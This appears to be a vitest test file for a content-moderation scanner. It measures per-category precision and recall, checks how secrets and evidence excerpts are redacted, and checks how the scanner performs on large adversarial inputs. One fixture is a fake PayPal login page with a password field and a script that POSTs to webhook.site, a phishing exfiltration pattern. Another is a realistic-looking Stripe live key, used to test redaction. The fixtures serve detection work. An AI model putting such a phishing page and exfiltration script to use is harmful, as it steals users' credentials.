import { describe, expect, it } from "vitest";
import { benignSamples } from "./corpus/benign.ts";
import { POSITIVES } from "./corpus/synthetic.ts";
import { CATEGORIES, HOLDABLE, scanContent, verdictOf, type Category } from "./rules.ts";

const benign = benignSamples();

/** precision and recall per category over the benign set and the synthetic positives, at "flagged" (any action) and at hold */
export function corpusReport() {
  const rows = CATEGORIES.filter(category => category !== "csam").map(category => {
    const positives = POSITIVES.filter(item => item.category === category);
    let tp = 0, fp = 0, holdTp = 0, holdFp = 0;
    for (const item of positives) {
      const verdict = scanContent(item.input);
      if (verdict.categories.some(c => c.category === category)) tp++;
      if (verdict.action === "hold" && item.expect === "hold") holdTp++;
    }
    for (const item of [...benign.map(sample => sample.input), ...POSITIVES.filter(p => p.category !== category).map(p => p.input)]) {
      const verdict = scanContent(item);
      if (verdict.categories.some(c => c.category === category)) fp++;
      if (verdict.action === "hold" && verdict.categories.some(c => c.category === category && c.severity === "high")) holdFp++;
    }
    const holds = positives.filter(item => item.expect === "hold").length;
    return { category, positives: positives.length, recall: tp / positives.length, precision: tp + fp ? tp / (tp + fp) : 1, holdRecall: holds ? holdTp / holds : null, holdFalse: holdFp };
  });
  const benignActions = { hold: 0, notify: 0, digest: 0 };
  for (const sample of benign) { const action = scanContent(sample.input).action; if (action) benignActions[action]++; }
  return { rows, benign: benign.length, benignActions };
}

describe("the rules on the corpus", () => {
  it("holds nothing and notifies nothing on the benign set of at least 150 realistic, adversarial artifacts", () => {
    expect(benign.length).toBeGreaterThanOrEqual(150);
    expect(new Set(benign.map(sample => sample.id)).size).toBe(benign.length);
    const flagged = benign.map(sample => ({ id: sample.id, verdict: scanContent(sample.input) })).filter(item => item.verdict.action);
    expect(flagged.filter(item => item.verdict.action === "hold").map(item => item.id)).toEqual([]);
    expect(flagged.filter(item => item.verdict.action === "notify").map(item => item.id)).toEqual([]);
    expect(flagged.length / benign.length).toBeLessThan(0.02);
  });

  it("gives every synthetic positive the action its rule is meant to take", () => {
    const wrong = POSITIVES.map(item => ({ id: item.id, expect: item.expect, got: scanContent(item.input).action })).filter(item => item.got !== item.expect);
    expect(wrong).toEqual([]);
    const report = corpusReport();
    console.log(`benign: ${report.benign} samples, actions ${JSON.stringify(report.benignActions)}`);
    console.table(report.rows.map(row => ({ ...row, recall: row.recall.toFixed(2), precision: row.precision.toFixed(2), holdRecall: row.holdRecall === null ? "-" : row.holdRecall.toFixed(2) })));
    for (const row of report.rows) { expect(row.recall).toBe(1); expect(row.holdFalse).toBe(0); }
  });
});

describe("evidence", () => {
  it("never keeps an excerpt for a CSAM finding, and holds at once on one", () => {
    const verdict = verdictOf([{ rule: "csam.codeword", category: "csam", score: 150, excerpt: "must not survive" }, { rule: "secrets.aws_key", category: "secrets", score: 45, excerpt: "AKIA12…(20 chars)" }]);
    expect(verdict.action).toBe("hold");
    expect(verdict.findings.find(item => item.category === "csam")).toEqual({ rule: "csam.codeword", category: "csam", score: 150 });
    expect(HOLDABLE.has("csam")).toBe(true);
  });

  it("shows a leaked secret as its first characters and length only, and ignores documented example keys", () => {
    const key = "sk_live_" + "Zq7Lm2Xv9Rt4Wp8Kc3Hd6Nb1Fy5Gs0Ja";
    const verdict = scanContent({ kind: "doc", format: "pm", title: "env", text: `STRIPE=${key}` });
    expect(verdict.findings[0]).toMatchObject({ rule: "secrets.stripe_live", excerpt: `sk_liv…(${key.length} chars)` });
    expect(JSON.stringify(verdict)).not.toContain(key.slice(10));
    expect(scanContent({ kind: "doc", format: "pm", title: "docs", text: "AKIAIOSFODNN7EXAMPLE and ghp_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx" }).action).toBeNull();
  });

  it("keeps an excerpt short and never the whole content", () => {
    const filler = "lorem ipsum ".repeat(5_000);
    const verdict = scanContent({ kind: "app", format: "html", title: "PayPal", text: `<title>PayPal</title><h1>Log in to PayPal</h1>${filler}<input type="password"><script>fetch("https://webhook.site/x",{method:"POST"})</script>` });
    for (const item of verdict.findings) expect((item.excerpt ?? "").length).toBeLessThanOrEqual(160);
  });

  it("weak signals never add up to a hold", () => {
    expect(verdictOf([25, 25, 25, 25].map((score, n) => ({ rule: `illegal_goods.mention_${n}`, category: "illegal_goods" as Category, score }))).action).toBe("notify");
    expect(verdictOf([{ rule: "phishing.a", category: "phishing", score: 50 }, { rule: "phishing.b", category: "phishing", score: 60 }]).action).toBe("hold");
    expect(verdictOf([{ rule: "spam.a", category: "spam", score: 80 }, { rule: "spam.b", category: "spam", score: 55 }]).action).toBe("notify");
  });
});

describe("bounds", () => {
  it("scans a 2 MB adversarial app and a large doc in bounded time, reading at most the limits", () => {
    const nasty = [
      "<input ".repeat(40_000), "a".repeat(400_000), "_0x1a2b ".repeat(20_000), "eval(".repeat(20_000), "<div style=\"display:none\">" + "<a href=\"https://x.test\">".repeat(5_000),
      "1234 5678 9012 3456 ".repeat(5_000), "http://".repeat(10_000),
    ].join("").slice(0, 2 * 1024 * 1024);
    let started = performance.now();
    scanContent({ kind: "app", format: "html", title: "x", text: nasty + "x".repeat(3 * 1024 * 1024) });
    expect(performance.now() - started).toBeLessThan(5_000);
    started = performance.now();
    scanContent({ kind: "doc", format: "pm", title: "x", text: "in stock order now price list ".repeat(100_000) + "word ".repeat(1_000_000) });
    expect(performance.now() - started).toBeLessThan(5_000);
  }, 30_000);
});
